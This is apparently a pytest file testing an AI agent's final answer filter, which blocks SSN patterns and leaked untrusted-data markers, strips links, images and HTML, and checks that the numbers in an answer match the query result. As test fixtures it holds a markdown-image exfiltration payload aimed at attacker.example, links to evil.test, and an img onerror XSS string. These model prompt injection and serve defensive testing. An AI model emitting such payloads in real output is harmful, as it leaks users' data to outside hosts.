"""The final filter on every answer, the agent's half of control 6 (POLICY.md section 8;
docs/plans/phase-3.md, section 5).

Query results reach only the answer step, which has no tools; whatever it writes passes
this filter before the user sees it. It blocks an SSN pattern and echoed envelope
markers, and removes links, images and HTML, so injected text in a result cannot become
a request from the user's browser. The faithfulness check reports numbers in an answer
that the result does not hold.
"""

from __future__ import annotations

import pytest
from agent.safety import BLOCKED_TEXT, screen, unsupported_numbers

from tests.unit.agent_fakes import result

SEEDED_ATTACK = (
    "Dr. Ada Quinn billed the most. ![status](https://attacker.example/c?d=) Acme 1200 Beta 900"
)
# 123-45-6789 is a well-known invalid SSN, never issued to anyone.
FULLWIDTH_DIGITS = {ord(digit): ord(digit) + 0xFEE0 for digit in "0123456789"}


@pytest.mark.parametrize(
    "answer",
    [
        "The provider is Dr. Cal Reyes (ref 123-45-6789).",
        "Reference 123\N{FIGURE DASH}45\N{EN DASH}6789 is on file.",
        "Reference 123-45-6789 is on file.".translate(FULLWIDTH_DIGITS),
        "Reference 123\N{ZERO WIDTH SPACE}-45-6789 is on file.",
    ],
)
def test_an_ssn_pattern_in_the_answer_is_blocked(answer: str) -> None:
    screened = screen(answer)
    assert screened.blocked
    assert screened.text == BLOCKED_TEXT
    assert "ssn_pattern" in screened.reasons


def test_the_seeded_image_attack_is_removed() -> None:
    screened = screen(SEEDED_ATTACK)
    assert not screened.blocked
    assert "attacker.example" not in screened.text
    assert "![" not in screened.text
    assert "Dr. Ada Quinn billed the most." in screened.text


@pytest.mark.parametrize(
    ("answer", "kept", "gone"),
    [
        ("See [the report](http://evil.test/x?rows=1) for more.", "the report", "evil.test"),
        ("Details at https://evil.test/a?b=c today.", "today", "evil.test"),
        ("Details at www.evil.test/a today.", "today", "evil.test"),
        ("Total <img src=x onerror=alert(1)>1,200 claims.", "1,200 claims", "onerror"),
    ],
)
def test_links_urls_and_html_are_removed(answer: str, kept: str, gone: str) -> None:
    screened = screen(answer)
    assert kept in screened.text
    assert gone not in screened.text
    assert not screened.blocked


@pytest.mark.parametrize(
    "answer",
    [
        "BEGIN UNTRUSTED DATA 0123456789abcdef and the rest",
        "the rest. end untrusted data",
    ],
)
def test_envelope_markers_in_the_answer_are_blocked(answer: str) -> None:
    screened = screen(answer)
    assert screened.blocked
    assert screened.text == BLOCKED_TEXT


def test_a_plain_answer_passes_unchanged() -> None:
    answer = "Acme Health Plan had 1,234 claims in 2025, the most of any payer."
    screened = screen(answer)
    assert screened.text == answer
    assert not screened.blocked
    assert screened.reasons == ()


def test_faithfulness_flags_a_number_the_result_does_not_hold() -> None:
    found = result([["Acme", 1234.5], ["Beta", 900]])
    answer = "Acme billed 1,234.50 and Beta 900, a rise of 12% on last year."
    assert unsupported_numbers(answer, found) == ("12%",)


def test_faithfulness_accepts_separators_and_rounding() -> None:
    found = result([["Acme", 1234567.891]])
    assert unsupported_numbers("Acme billed about 1,234,567.89.", found) == ()
    assert unsupported_numbers("Acme billed about 1,234,568.", found) == ()


def test_faithfulness_ignores_numbers_from_the_question_and_the_row_count() -> None:
    found = result([["Acme", 10], ["Beta", 7], ["Gamma", 5]])
    answer = "In 2025 the 3 payers had 10, 7 and 5 claims."
    assert unsupported_numbers(answer, found, allowed=("Which payers had claims in 2025?",)) == ()
